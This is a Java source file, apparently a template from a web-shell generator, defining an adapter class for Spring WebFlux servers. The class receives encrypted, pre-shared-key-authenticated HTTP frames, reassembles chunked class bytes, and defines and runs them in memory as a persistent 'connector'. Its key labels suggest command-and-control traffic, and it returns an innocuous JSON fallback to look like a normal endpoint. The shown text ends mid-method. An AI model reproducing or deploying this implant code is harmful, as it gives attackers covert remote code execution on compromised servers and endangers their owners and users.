package com.noone.javagen.adapter;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.OutputStream;
import java.security.MessageDigest;
import java.security.SecureRandom;
import java.util.Arrays;
import javax.crypto.Cipher;
import javax.crypto.Mac;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.IvParameterSpec;
import javax.crypto.spec.SecretKeySpec;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.net.URLDecoder;
import java.util.Locale;
import java.util.Enumeration;
import java.util.concurrent.CompletableFuture;
import java.util.zip.GZIPInputStream;

import org.springframework.core.io.buffer.DataBuffer;
import org.springframework.core.io.buffer.DataBufferUtils;
import org.springframework.http.HttpHeaders;
import org.springframework.http.HttpStatus;
import org.springframework.http.ResponseEntity;
import org.springframework.http.server.reactive.ServerHttpResponse;
import org.springframework.web.server.ServerWebExchange;
import reactor.core.publisher.Flux;
import reactor.core.publisher.FluxSink;
import reactor.core.publisher.Mono;
import reactor.core.scheduler.Schedulers;

public abstract class NoOneWebFluxAdapterBase extends ClassLoader {
    protected static final int NN_MIN_FRAME_SIZE = 76;
    protected static final int NN_MAX_FRAME_SIZE = 1048652;
    private static final int NN_MIN_DUPLEX_SIZE = 52;
    protected volatile Object connector;
    protected static volatile Object sharedConnector;
    private static volatile byte[] sharedConnectorDigest;
    private static volatile Object streamBridge;

    protected NoOneWebFluxAdapterBase() {
        super(resolveParentLoader());
    }
    protected NoOneWebFluxAdapterBase(ClassLoader parent) {
        super(parent);
    }
    protected static ClassLoader resolveParentLoader() {
        ClassLoader cl = NoOneWebFluxAdapterBase.class.getClassLoader();
        if (cl == null) cl = Thread.currentThread().getContextClassLoader();
        return cl;
    }

    protected Class<?> defineEphemeralClass(String className, byte[] bytes) {
        try {
            java.lang.reflect.Constructor ctor = getClass().getDeclaredConstructor(new Class[0]);
            ctor.setAccessible(true);
            NoOneWebFluxAdapterBase loader = (NoOneWebFluxAdapterBase) ctor.newInstance(new Object[0]);
            return loader.defineClass(className, bytes, 0, bytes.length);
        } catch (Throwable error) {
            throw new IllegalStateException(error);
        }
    }

    protected boolean bridgeCommand(Object value) {
        if (!(value instanceof Object[])) return false;
        Object[] command = (Object[]) value;
        if (command.length == 4 && "install_bridge".equals(command[0])
                && command[1] instanceof String && command[2] instanceof byte[] && command[3] != null) {
            try {
                Class<?> type = defineEphemeralClass((String) command[1], (byte[]) command[2]);
                Object bridge = type.getConstructor(new Class[0]).newInstance(new Object[0]);
                if (!bridge.equals(new Object[]{"init", command[3]})) return false;
                Object previous;
                synchronized (getClass()) {
                    previous = streamBridge;
                    streamBridge = bridge;
                }
                nnShutdown(previous);
                return true;
            } catch (Throwable error) {
                return false;
            }
        }
        if ((command.length == 2 || command.length == 3) && "bootstrap_connector".equals(command[0]) && command[1] != null) {
            byte[] nextDigest = command.length == 3 && command[2] instanceof byte[] ? (byte[]) command[2] : null;
            Object oldConn;
            Object oldBridge;
            synchronized (getClass()) {
                if (sharedConnector != null && (nextDigest == null || Arrays.equals(sharedConnectorDigest, nextDigest))) {
                    connector = sharedConnector;
                    return true;
                }
                oldConn = sharedConnector;
                oldBridge = streamBridge;
                sharedConnector = command[1];
                sharedConnectorDigest = nextDigest;
                streamBridge = null;
                connector = sharedConnector;
                if (oldConn != null) new SecureRandom().nextBytes(BOOT_ID);
            }
            nnShutdown(oldBridge);
            nnShutdown(oldConn);
            return true;
        }
        if (command.length == 1 && "uninstall_bridge".equals(command[0])) {
            Object bridge;
            synchronized (getClass()) {
                bridge = streamBridge;
                streamBridge = null;
            }
            nnShutdown(bridge);
            return true;
        }
        return false;
    }

    private static void nnShutdown(Object target) {
        if (target == null) return;
        try { target.equals(new Object[]{"shutdown"}); } catch (Throwable ignored) { }
    }

    @Override
    public boolean equals(Object value) {
        if (bridgeCommand(value)) return true;
        return super.equals(value);
    }

    protected void shutdownAdapter() {
        Object oldConn;
        Object oldBridge;
        synchronized (getClass()) {
            oldConn = sharedConnector != null ? sharedConnector : connector;
            oldBridge = streamBridge;
            sharedConnector = null;
            sharedConnectorDigest = null;
            streamBridge = null;
            connector = null;
        }
        nnShutdown(oldBridge);
        nnShutdown(oldConn);
    }
    protected static String cfgPskHex() {
        return "__NN_PSK_HEX__";
    }
    protected static String cfgSiteBaseIdHex() { return ""; }
    protected static int cfgRuntimeFlags() { return 1; }

    protected static String cfgTrafficMode() {
        return "__NN_TRAFFIC_MODE__";
    }
    protected static String cfgTrafficName() {
        return "__NN_TRAFFIC_NAME__";
    }
    protected static String cfgTrafficValue() {
        return "__NN_TRAFFIC_VALUE__";
    }
    protected static String cfgRequestMethod() {
        return "POST";
    }
    protected static String cfgRequestContentType() {
        return "";
    }
    protected static String cfgRequestCarrierType() { return "raw_body"; }
    protected static String cfgRequestFieldName() { return "payload"; }
    protected static String cfgRequestEncoding() { return "raw"; }
    protected static String[] cfgReqMatchRules() { return new String[0]; }
    protected static String cfgReqLeftAnchor() { return ""; }
    protected static String cfgReqRightAnchor() { return ""; }
    protected static String[] cfgReqHeaders() { return new String[0]; }
    protected static String[] cfgReqQueryParams() { return new String[0]; }
    protected static String[] cfgReqCookies() { return new String[0]; }
    protected static String[] cfgReqExtraFields() { return new String[0]; }
    protected static String cfgReqFileName() { return ""; }
    protected static String cfgReqPartContentType() { return ""; }
    protected static int cfgMaxEncodedBodyBytes() { return NN_MAX_FRAME_SIZE; }
    protected static int cfgRespStatus() { return 200; }
    protected static String cfgRespContentType() { return "application/octet-stream"; }
    protected static String[] cfgRespHeaders() { return new String[0]; }
    protected static boolean cfgRespHasCacheControl() { return false; }
    protected static String cfgRespCarrierType() { return "raw_body"; }
    protected static String cfgRespCarrierField() { return ""; }
    protected static String cfgRespTemplatePrefix() { return ""; }
    protected static String cfgRespTemplateSuffix() { return ""; }
    protected static String cfgRespTemplate() { return ""; }
    protected static String cfgRespLeftAnchor() { return ""; }
    protected static String cfgRespRightAnchor() { return ""; }
    protected static String cfgRespFileName() { return ""; }
    protected static String cfgRespPartContentType() { return ""; }
    protected static String[] cfgRespExtraFields() { return new String[0]; }
    protected static String cfgRespEncoding() { return "raw"; }
    protected static int cfgFallbackStatus() { return 200; }
    protected static String cfgFallbackContentType() { return "application/json"; }
    protected static String cfgFallbackBody() { return "{\"status\":\"ok\"}"; }
    protected boolean standaloneEntry() { return false; }
    private static Object[] duplexFormat() {
        return new Object[]{cfgRespCarrierType(), cfgRespEncoding(), cfgRespTemplatePrefix(),
                cfgRespTemplateSuffix(), cfgRespHeaders(), Integer.valueOf(cfgRespStatus())};
    }
    protected static byte[] handleBootstrapFrame(byte[] wire, Object hostHook,
                                                 String pskHex, String siteBaseIdHex, int runtimeFlags) {
        return handle(wire, hostHook, pskHex, siteBaseIdHex, runtimeFlags);
    }

    protected static byte[] handleBootstrapFrameChunked(byte[] wire, Object hostHook,
                                                        String pskHex, String siteBaseIdHex, int runtimeFlags) {
        return handleChunked(wire, hostHook, pskHex, siteBaseIdHex, runtimeFlags);
    }


private static final int HEADER_BYTES = 56;
    private static final int FRAME_HEADER_BYTES = 48;
    private static final int MAX_PAYLOAD_BYTES = 262144;
    private static final int MAX_CHUNKS = 64;
    private static final int MAX_TRANSFERS = 4;
    private static final long TRANSFER_LIFETIME_MILLIS = 60000L;
    private static final int FLAG_RESPONSE = 0x01;
    private static final int FLAG_ERROR = 0x10;
    private static final int FLAG_BOOTSTRAP = 0x20;
    private static final int FLAG_DUPLEX = 0x40;
    private static final int OP_STAGE_CHUNK = 1;
    private static final int OP_STAGE_INLINE_EXEC = 2;
    private static final int OP_CHUNKED_FRAME = 3;
    private static final int OP_PULL_RESPONSE = 4;

    private static final Object[] TRANSFERS = new Object[MAX_TRANSFERS];
    private static Object[] frameTransfers;
    private static Object[] respTransfers;
    private static final byte[][] REPLAY_NONCES = new byte[256][];
    private static final byte[] BOOT_ID = new byte[8];
    private static final SecureRandom NN_RANDOM = new SecureRandom();
    private static volatile byte[][] cachedKeys;
    private static int replayCursor;

    static {
        NN_RANDOM.nextBytes(BOOT_ID);
    }


    static byte[] handle(byte[] wire, Object hostHook,
                         String pskHex, String siteBaseIdHex, int runtimeFlags) {
        Object[] context = authenticate(wire, hostHook, pskHex, siteBaseIdHex, runtimeFlags);
        if (context == null) return null;
        byte[] header = (byte[]) context[0];
        byte[] plain = (byte[]) context[8];
        int mode = header[2] & 15;
        int flags = header[3] & 255;
        if ((flags & FLAG_BOOTSTRAP) == 0) {
            if (connectorActive(hostHook) || (flags & FLAG_DUPLEX) != 0) return null;
            return response(context, FLAG_BOOTSTRAP | FLAG_ERROR, challenge(runtimeFlags));
        }
        if ((flags & FLAG_RESPONSE) != 0 || mode != 0
                || plain.length < 6 || !validMagic(plain)) {
            return null;
        }
        return executeBootstrapStage(context, plain[5] & 255, plain);
    }

    private static byte[] handleChunked(byte[] wire, Object hostHook, String pskHex,
                                        String siteBaseIdHex, int runtimeFlags) {
        Object[] context = authenticate(wire, hostHook, pskHex, siteBaseIdHex, runtimeFlags);
        if (context == null) return null;
        byte[] header = (byte[]) context[0];
        byte[] plain = (byte[]) context[8];
        int mode = header[2] & 15;
        int flags = header[3] & 255;
        if ((flags & FLAG_BOOTSTRAP) == 0) {
            if (connectorActive(hostHook) || (flags & FLAG_DUPLEX) != 0) return null;
            return response(context, FLAG_BOOTSTRAP | FLAG_ERROR, challenge(runtimeFlags));
        }
        if ((flags & FLAG_RESPONSE) != 0 || mode != 0
                || plain.length < 6 || !validMagic(plain)) {
            return null;
        }
        int operation = plain[5] & 255;
        if (operation == OP_PULL_RESPONSE) {
            if (!connectorActive(hostHook)) {
                return response(context, FLAG_BOOTSTRAP | FLAG_ERROR, challenge(runtimeFlags));
            }
            return pullWebFluxResponse(context, plain);
        }
        if (plain.length < HEADER_BYTES) {
            return bootstrapError(context, "chunk_invalid");
        }
        if (operation == OP_CHUNKED_FRAME) {
            if (!connectorActive(hostHook)) {
                return response(context, FLAG_BOOTSTRAP | FLAG_ERROR, challenge(runtimeFlags));
            }
            return handleWebFluxChunkedFrame(context, plain);
        }
        return executeBootstrapStage(context, operation, plain);
    }

    private static byte[] executeBootstrapStage(Object[] context, int operation, byte[] plain) {
        if (plain.length < HEADER_BYTES + 4 || (operation != OP_STAGE_CHUNK && operation != OP_STAGE_INLINE_EXEC)) {
            return bootstrapError(context, "chunk_invalid");
        }
        int compression = plain[6] & 255;
        int metadataLength = plain[7] & 255;
        int chunkIndex = (java.nio.ByteBuffer.wrap(plain).getShort(16) & 65535);
        int totalChunks = (java.nio.ByteBuffer.wrap(plain).getShort(18) & 65535);
        int totalPayloadLength = java.nio.ByteBuffer.wrap(plain).getInt(20);
        int payloadOffset = HEADER_BYTES + metadataLength;
        String metadata = compression > 1 || totalChunks < 1 || totalChunks > MAX_CHUNKS
                || totalPayloadLength < 0 || totalPayloadLength > MAX_PAYLOAD_BYTES || payloadOffset > plain.length
                ? "" : new String(plain, HEADER_BYTES, metadataLength, java.nio.charset.Charset.forName("UTF-8"));
        if (!validClassName(metadata)) {
            return bootstrapError(context, "chunk_invalid");
        }
        byte[] digest = new byte[32];
        System.arraycopy(plain, 24, digest, 0, digest.length);
        byte[] payload = Arrays.copyOfRange(plain, payloadOffset, plain.length);
        context[6] = metadata;
        context[7] = digest;
        if (operation == OP_STAGE_INLINE_EXEC) return inlineExecute(context, compression,
                chunkIndex, totalChunks, totalPayloadLength, payload);
        byte[] result = stageChunk(context, chunkIndex, totalChunks, totalPayloadLength, compression,
                Arrays.copyOfRange(plain, 8, 16), payload);
        return result == null ? loadConnector(context, compression, (byte[]) context[9]) : result;
    }

    private static Object[] authenticate(byte[] wire, Object hostHook, String pskHex, String siteBaseIdHex, int runtimeFlags) {
        byte[] psk = bootstrapDecodeHex(pskHex, 32);
        if (psk == null) return null;
        byte[] siteBaseId = siteBaseIdHex == null || siteBaseIdHex.length() == 0
                ? defaultSiteBaseId(psk) : bootstrapDecodeHex(siteBaseIdHex, 12);
        if (siteBaseId == null) return null;
        byte[][] keys = keys(psk, siteBaseId);
        Object[] frame = unpackStateless(wire, false, keys, siteBaseId, true);
        if (frame == null) return null;
        return new Object[]{(byte[]) frame[7], (byte[]) frame[3], psk, siteBaseId, hostHook,
                Integer.valueOf(runtimeFlags), null, null, (byte[]) frame[4], null};
    }

    private static int peekFrameFlags(byte[] wire) {
        try {
            byte[] psk = bootstrapDecodeHex(cfgPskHex(), 32);
            if (psk == null) return -1;
            String siteHex = cfgSiteBaseIdHex();
            byte[] siteBaseId = siteHex == null || siteHex.length() == 0
                    ? defaultSiteBaseId(psk) : bootstrapDecodeHex(siteHex, 12);
            if (siteBaseId == null) return -1;
            Object[] frame = unpackStateless(wire, false, keys(psk, siteBaseId), siteBaseId, false);
            return frame == null ? -1 : ((Integer) frame[1]).intValue();
        } catch (Throwable ignored) {
            return -1;
        }
    }

    private static boolean connectorActive(Object hostHook) {
        return activeConnector(hostHook) != null;
    }

    private static Object activeConnector(Object hostHook) {
        if (sharedConnector != null) return sharedConnector;
        if (hostHook instanceof NoOneWebFluxAdapterBase) {
            return ((NoOneWebFluxAdapterBase) hostHook).connector;
        }
        return null;
    }

    private static byte[][] keys(byte[] psk, byte[] siteBaseId) {
        byte[][] current = cachedKeys;
        if (current != null && Arrays.equals(psk, current[6]) && Arrays.equals(siteBaseId, current[7])) return current;
        byte[] prk = hmac(siteBaseId, psk, 0, psk.length);
        byte[][] result = new byte[][]{
                hmac(prk, ascii("nnep5/magic\u0001"), 0, 12), hmac(prk, ascii("nnep5/c2e/enc\u0001"), 0, 14),
                hmac(prk, ascii("nnep5/c2e/mac\u0001"), 0, 14), hmac(prk, ascii("nnep5/e2c/enc\u0001"), 0, 14),
                hmac(prk, ascii("nnep5/e2c/mac\u0001"), 0, 14), prk, psk.clone(), siteBaseId.clone()};
        cachedKeys = result;
        return result;
    }

    private static byte[] challenge(int runtimeFlags) {
        byte[] challenge = new byte[24];
        challenge[0] = 'N';
        challenge[1] = 'N';
        challenge[2] = 'B';
        challenge[3] = 'S';
        challenge[4] = 5;
        challenge[5] = 1;
        challenge[6] = 5;
        java.nio.ByteBuffer.wrap(challenge).putInt(8, runtimeFlags);
        java.nio.ByteBuffer.wrap(challenge).putInt(12, MAX_PAYLOAD_BYTES);
        System.arraycopy(BOOT_ID, 0, challenge, 16, BOOT_ID.length);
        return challenge;
    }

    private static byte[] stageChunk(Object[] context, int chunkIndex, int totalChunks,
                                     int totalPayloadLength, int compression,
                                     byte[] transferId, byte[] chunk) {
        if (chunkIndex < 0 || chunkIndex >= totalChunks || chunk.length > MAX_PAYLOAD_BYTES) {
            return bootstrapError(context, "chunk_invalid");
        }
        synchronized (TRANSFERS) {
            if (sharedConnector != null && Arrays.equals(sharedConnectorDigest, (byte[]) context[7])) {
                return response(context, FLAG_BOOTSTRAP, new byte[]{'N', 'N', 'B', 'S', 5, 1, 0, 0});
            }
            long now = System.currentTimeMillis();
            evictTransfers(now);
            int transferSlot = -1;
            for (int index = 0; index < TRANSFERS.length; index++) {
                Object[] candidate = (Object[]) TRANSFERS[index];
                if (candidate != null && Arrays.equals((byte[]) candidate[0], transferId)) {
                    transferSlot = index;
                    if (!matchingTransfer(candidate, (byte[]) context[7], totalChunks,
                            totalPayloadLength, (String) context[6], compression)) {
                        TRANSFERS[index] = null;
                        transferSlot = -1;
                    }
                    break;
                }
            }
            if (transferSlot < 0) {
                transferSlot = allocateTransfer();
                if (transferSlot < 0) return bootstrapError(context, "transfer_limit");
                TRANSFERS[transferSlot] = new Object[]{transferId.clone(), ((byte[]) context[7]).clone(),
                        Integer.valueOf(totalChunks), Integer.valueOf(totalPayloadLength), context[6],
                        Integer.valueOf(compression), new byte[totalChunks][], Long.valueOf(now)};
            }
            Object[] transfer = (Object[]) TRANSFERS[transferSlot];
            transfer[7] = Long.valueOf(now);
            byte[][] chunks = (byte[][]) transfer[6];
            if (chunks[chunkIndex] != null && !Arrays.equals(chunks[chunkIndex], chunk)) {
                TRANSFERS[transferSlot] = null;
                return bootstrapError(context, "chunk_invalid");
            }
            chunks[chunkIndex] = chunk;
            int nextIndex = nextChunk(chunks);
            if (nextIndex >= 0) {
                byte[] acknowledgement = new byte[]{'N', 'N', 'B', 'S', 5, 0, 0, 0};
                java.nio.ByteBuffer.wrap(acknowledgement).putShort(6, (short) nextIndex);
                return response(context, FLAG_BOOTSTRAP, acknowledgement);
            }
            byte[] completed = join(chunks, totalPayloadLength);
            TRANSFERS[transferSlot] = null;
            if (completed == null) return bootstrapError(context, "chunk_invalid");
            context[9] = completed;
            return null;
        }
    }

    private static byte[] inlineExecute(Object[] context, int compression, int chunkIndex,
                                        int totalChunks, int totalPayloadLength, byte[] payload) {
        if (chunkIndex != 0 || totalChunks != 1 || payload.length < 4) {
            return bootstrapError(context, "chunk_invalid");
        }
        int connectorLength = java.nio.ByteBuffer.wrap(payload).getInt(0);
        if (connectorLength != totalPayloadLength || connectorLength < 0
                || connectorLength > payload.length - 4 - NN_MIN_FRAME_SIZE) {
            return bootstrapError(context, "chunk_invalid");
        }
        try {
            byte[] rawBytes = decompress(Arrays.copyOfRange(payload, 4, connectorLength + 4), compression);
            if (!MessageDigest.isEqual((byte[]) context[7], MessageDigest.getInstance("SHA-256").digest(rawBytes))) {
                return bootstrapError(context, "digest_mismatch");
            }
            Object connector = createConnector(context, rawBytes, null);
            try {
                byte[][] holder = new byte[1][];
                byte[] innerWire = Arrays.copyOfRange(payload, connectorLength + 4, payload.length);
                if (!connector.equals(new Object[]{"frame", innerWire, holder,
                        Integer.valueOf((int) (System.currentTimeMillis() / 1000L))}) || holder[0] == null) {
                    return bootstrapError(context, "load_failed");
                }
                return holder[0];
            } finally {
                nnShutdown(connector);
            }
        } catch (Throwable error) {
            return bootstrapError(context, "load_failed");
        }
    }

    private static byte[] loadConnector(Object[] context, int compression, byte[] payload) {
        try {
            byte[] rawBytes = decompress(payload, compression);
            if (!MessageDigest.isEqual((byte[]) context[7], MessageDigest.getInstance("SHA-256").digest(rawBytes))) {
                return bootstrapError(context, "digest_mismatch");
            }
            Object connector = createConnector(context, rawBytes, context[4]);
            if (!context[4].equals(new Object[]{"bootstrap_connector", connector, context[7]})) {
                return bootstrapError(context, "load_failed");
            }
        } catch (Throwable error) {
            return bootstrapError(context, "load_failed");
        }
        return response(context, FLAG_BOOTSTRAP, new byte[]{'N', 'N', 'B', 'S', 5, 1, 0, 0});
    }

    private static Object createConnector(Object[] context, byte[] rawBytes, Object hostHook) throws Exception {
        Class<?> type = ((NoOneWebFluxAdapterBase) context[4]).defineBootstrapClass((String) context[6], rawBytes);
        return type.getConstructor(new Class[]{byte[].class, byte[].class, Integer.TYPE, Object.class})
                .newInstance(new Object[]{context[2], context[3], context[5], hostHook});
    }

    protected Class<?> defineBootstrapClass(String className, byte[] bytes) {
        return defineEphemeralClass(className, bytes);
    }

    private static byte[] decompress(byte[] payload, int compression) throws Exception {
        if (compression == 0) return payload;
        GZIPInputStream input = new GZIPInputStream(new ByteArrayInputStream(payload));
        try {
            ByteArrayOutputStream output = new ByteArrayOutputStream(Math.min(payload.length * 2, MAX_PAYLOAD_BYTES));
            byte[] buffer = new byte[4096];
            int count;
            while ((count = input.read(buffer)) >= 0) {
                if (output.size() + count > MAX_PAYLOAD_BYTES) throw new IllegalArgumentException("payload_too_large");
                output.write(buffer, 0, count);
            }
            return output.toByteArray();
        } finally {
            input.close();
        }
    }

    private static boolean matchingTransfer(Object[] values, byte[] digest, int chunks,
                                            int length, String metadata, int compression) {
        return Arrays.equals((byte[]) values[1], digest) && ((Integer) values[2]).intValue() == chunks
                && ((Integer) values[3]).intValue() == length && values[4].equals(metadata)
                && ((Integer) values[5]).intValue() == compression;
    }

    private static int allocateTransfer() {
        for (int index = 0; index < TRANSFERS.length; index++) if (TRANSFERS[index] == null) return index;
        return -1;
    }

    private static void evictTransfers(long now) {
        for (int index = 0; index < TRANSFERS.length; index++) {
            Object[] transfer = (Object[]) TRANSFERS[index];
            if (transfer != null && now - ((Long) transfer[7]).longValue() > TRANSFER_LIFETIME_MILLIS) {
                TRANSFERS[index] = null;
            }
        }
    }

    private static int nextChunk(byte[][] chunks) {
        for (int index = 0; index < chunks.length; index++) {
            if (chunks[index] == null) return index;
        }
        return -1;
    }

    private static byte[] join(byte[][] chunks, int totalLength) {
        byte[] output = new byte[totalLength];
        int offset = 0;
        for (byte[] chunk : chunks) {
            if (chunk.length > totalLength - offset) return null;
            System.arraycopy(chunk, 0, output, offset, chunk.length);
            offset += chunk.length;
        }
        return offset == totalLength ? output : null;
    }

    private static byte[] bootstrapError(Object[] context, String errorCode) {
        return response(context, FLAG_BOOTSTRAP | FLAG_ERROR,
                concat(new byte[]{'N', 'N', 'B', 'S', 5, (byte) 255}, ascii(errorCode)));
    }

    private static byte[] response(Object[] context, int flags, byte[] plain) {
        byte[] request = (byte[]) context[0];
        int mode = request[2] & 15;
        int suite = request[4] & 255;
        byte[][] keys = keys((byte[]) context[2], (byte[]) context[3]);
        byte[] inner = new byte[FRAME_HEADER_BYTES + plain.length];
        inner[0] = keys[0][0];
        inner[1] = keys[0][1];
        inner[2] = (byte) (0x50 | (mode & 15));
        inner[3] = (byte) (FLAG_RESPONSE | flags);
        inner[4] = (byte) suite;
        inner[5] = (byte) (plain.length >>> 16);
        inner[6] = (byte) (plain.length >>> 8);
        inner[7] = (byte) plain.length;
        System.arraycopy(context[3], 0, inner, 8, 12);
        System.arraycopy(request, 20, inner, 20, 4);
        byte[] nonce = new byte[12];
        NN_RANDOM.nextBytes(nonce);
        writeBigEndianInt(nonce, 0, (int) (System.currentTimeMillis() / 1000L));
        System.arraycopy(nonce, 0, inner, 24, 12);
        System.arraycopy(request, 36, inner, 36, 12);
        System.arraycopy(plain, 0, inner, FRAME_HEADER_BYTES, plain.length);
        byte[] outerNonce = new byte[12];
        NN_RANDOM.nextBytes(outerNonce);
        return sealStateless(suite, keys, inner, outerNonce);
    }

    private static boolean validMagic(byte[] plain) {
        return plain[0] == 'N' && plain[1] == 'N' && plain[2] == 'B'
                && plain[3] == 'S' && plain[4] == 5;
    }

    private static boolean validClassName(String value) {
        return value.length() > 0 && value.length() <= 255 && value.indexOf('/') < 0
                && value.indexOf('[') < 0 && value.indexOf(';') < 0;
    }

    private static byte[] defaultSiteBaseId(byte[] psk) {
        try {
            return Arrays.copyOf(MessageDigest.getInstance("SHA-256").digest(concat(ascii("NNEP2-EP"), psk)), 12);
        } catch (Exception error) {
            throw new IllegalStateException(error);
        }
    }

    private static byte[] bootstrapDecodeHex(String value, int length) {
        if (value == null || value.length() != length * 2) return null;
        byte[] decoded = new byte[length];
        for (int index = 0; index < length; index++) {
            int high = Character.digit(value.charAt(index * 2), 16);
            int low = Character.digit(value.charAt(index * 2 + 1), 16);
            if (high < 0 || low < 0) return null;
            decoded[index] = (byte) ((high << 4) | low);
        }
        return decoded;
    }

    private static byte[] hmac(byte[] key, byte[] value, int offset, int length) {
        try {
            Mac mac = Mac.getInstance("HmacSHA256");
            mac.init(new SecretKeySpec(key, "HmacSHA256"));
            mac.update(value, offset, length);
            return mac.doFinal();
        } catch (Exception error) {
            throw new IllegalStateException(error);
        }
    }

    private static byte[] hmacParts(byte[] key, byte[] first, byte[] second) {
        try {
            Mac mac = Mac.getInstance("HmacSHA256");
            mac.init(new SecretKeySpec(key, "HmacSHA256"));
            if (first != null) mac.update(first);
            if (second != null) mac.update(second);
            return mac.doFinal();
        } catch (Exception error) {
            throw new IllegalStateException(error);
        }
    }

    private static void writeBigEndianInt(byte[] out, int offset, int value) {
        out[offset] = (byte) (value >>> 24);
        out[offset + 1] = (byte) (value >>> 16);
        out[offset + 2] = (byte) (value >>> 8);
        out[offset + 3] = (byte) value;
    }

    private static long readUnsignedInt(byte[] value, int offset) {
        return ((value[offset] & 255L) << 24) | ((value[offset + 1] & 255L) << 16)
                | ((value[offset + 2] & 255L) << 8) | (value[offset + 3] & 255L);
    }

    private static byte[] statelessAad(int direction, int suite, int innerLength, byte[] outerNonce) {
        byte[] aad = new byte[19];
        aad[0] = 0x50;
        aad[1] = (byte) direction;
        aad[2] = (byte) suite;
        writeBigEndianInt(aad, 3, innerLength);
        System.arraycopy(outerNonce, 0, aad, 7, 12);
        return aad;
    }

    private static byte[] aesGcm(byte[] key, byte[] nonce, byte[] aad, byte[] source,
                                 int offset, int length, boolean encrypt) throws Exception {
        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(encrypt ? Cipher.ENCRYPT_MODE : Cipher.DECRYPT_MODE,
                new SecretKeySpec(Arrays.copyOf(key, 16), "AES"), new GCMParameterSpec(128, nonce));
        cipher.updateAAD(aad);
        return cipher.doFinal(source, offset, length);
    }

    private static byte[] aesCtr(byte[] key, byte[] nonce, byte[] source,
                                 int offset, int length, boolean encrypt) throws Exception {
        byte[] iv = new byte[16];
        System.arraycopy(nonce, 0, iv, 0, 12);
        iv[15] = 1;
        Cipher cipher = Cipher.getInstance("AES/CTR/NoPadding");
        cipher.init(encrypt ? Cipher.ENCRYPT_MODE : Cipher.DECRYPT_MODE,
                new SecretKeySpec(Arrays.copyOf(key, 16), "AES"), new IvParameterSpec(iv));
        return cipher.doFinal(source, offset, length);
    }

    private static byte[] sealStateless(int suite, byte[][] keys, byte[] inner, byte[] outerNonce) {
        try {
            byte[] aad = statelessAad(1, suite, inner.length, outerNonce);
            byte[] result = new byte[12 + inner.length + 16];
            System.arraycopy(outerNonce, 0, result, 0, 12);
            if (suite == 1) {
                byte[] ctAndTag = aesGcm(keys[3], outerNonce, aad, inner, 0, inner.length, true);
                System.arraycopy(ctAndTag, 0, result, 12, ctAndTag.length);
            } else {
                byte[] ct = aesCtr(keys[3], outerNonce, inner, 0, inner.length, true);
                System.arraycopy(ct, 0, result, 12, ct.length);
                byte[] tag = hmacParts(keys[4], aad, ct);
                System.arraycopy(tag, 0, result, 12 + ct.length, 16);
            }
            return result;
        } catch (Exception error) {
            throw new IllegalStateException(error);
        }
    }

    private static Object[] unpackStateless(byte[] wire, boolean expectResp, byte[][] keys,
                                            byte[] siteBaseId, boolean checkReplay) {
        if (wire == null || wire.length < NN_MIN_FRAME_SIZE || wire.length > NN_MAX_FRAME_SIZE) return null;
        byte[] outerNonce = Arrays.copyOfRange(wire, 0, 12);
        byte[] ct = Arrays.copyOfRange(wire, 12, wire.length - 16);
        byte[] tag = Arrays.copyOfRange(wire, wire.length - 16, wire.length);
        byte[] encKey = expectResp ? keys[3] : keys[1];
        byte[] macKey = expectResp ? keys[4] : keys[2];
        int direction = expectResp ? 1 : 0;
        byte[] inner = null;
        int matchedSuite = 0;
        for (int suite = 1; suite <= 2; suite++) {
            byte[] aad = statelessAad(direction, suite, ct.length, outerNonce);
            if (suite == 1) {
                try {
                    inner = aesGcm(encKey, outerNonce, aad, wire, 12, ct.length + 16, false);
                    matchedSuite = 1;
                    break;
                } catch (Throwable ignored) {
                }
            } else {
                byte[] expectedTag = Arrays.copyOf(hmacParts(macKey, aad, ct), 16);
                if (!MessageDigest.isEqual(expectedTag, tag)) continue;
                try {
                    inner = aesCtr(encKey, outerNonce, wire, 12, ct.length, false);
                    matchedSuite = 2;
                    break;
                } catch (Throwable ignored) {
                }
            }
        }
        if (inner == null || inner.length < FRAME_HEADER_BYTES) return null;
        if (inner[0] != keys[0][0] || inner[1] != keys[0][1]) return null;
        int version = (inner[2] & 255) >>> 4;
        int mode = inner[2] & 15;
        int flags = inner[3] & 255;
        int suite = inner[4] & 255;
        if (version != 5 || mode > 8 || suite != matchedSuite) return null;
        if (((flags & 1) != 0) != expectResp) return null;
        int payloadLength = ((inner[5] & 255) << 16) | ((inner[6] & 255) << 8) | (inner[7] & 255);
        if (payloadLength < 0 || payloadLength > 1048576 || payloadLength != inner.length - FRAME_HEADER_BYTES) {
            return null;
        }
        for (int index = 0; index < 12; index++) {
            if (inner[index + 8] != siteBaseId[index]) return null;
        }
        byte[] nonce = Arrays.copyOfRange(inner, 24, 36);
        if (!expectResp) {
            long currentSeconds = System.currentTimeMillis() / 1000L;
            long requestSeconds = readUnsignedInt(inner, 24);
            if (Math.abs(currentSeconds - requestSeconds) > 120L) return null;
            if (checkReplay) {
                synchronized (REPLAY_NONCES) {
                    for (byte[] previous : REPLAY_NONCES) {
                        if (previous != null && Arrays.equals(nonce, previous)) return null;
                    }
                    REPLAY_NONCES[replayCursor] = nonce;
                    replayCursor = (replayCursor + 1) & 255;
                }
            }
        }
        return new Object[]{Integer.valueOf(mode), Integer.valueOf(flags), Arrays.copyOfRange(inner, 36, 48),
                nonce, Arrays.copyOfRange(inner, FRAME_HEADER_BYTES, inner.length),
                Arrays.copyOfRange(inner, 20, 24), Integer.valueOf(suite),
                Arrays.copyOf(inner, FRAME_HEADER_BYTES)};
    }

    private static byte[] ascii(String value) {
        return value.getBytes(java.nio.charset.Charset.forName("UTF-8"));
    }

    private static byte[] concat(byte[]... values) {
        int length = 0;
        for (byte[] value : values) length += value.length;
        byte[] output = new byte[length];
        int offset = 0;
        for (byte[] value : values) {
            System.arraycopy(value, 0, output, offset, value.length);
            offset += value.length;
        }
        return output;
    }

    private static int b64Val(char c) {
        if (c >= 'A' && c <= 'Z') return c - 'A';
        if (c >= 'a' && c <= 'z') return c - 'a' + 26;
        if (c >= '0' && c <= '9') return c - '0' + 52;
        if (c == '+' || c == '-') return 62;
        if (c == '/' || c == '_') return 63;
        return -1;
    }

    protected static byte[] decodeBase64(String s) {
        if (s == null || s.length() == 0) {
            return new byte[0];
        }
        ByteArrayOutputStream out = new ByteArrayOutputStream((s.length() * 3) / 4);
        int buf = 0;
        int bits = 0;
        int len = s.length();
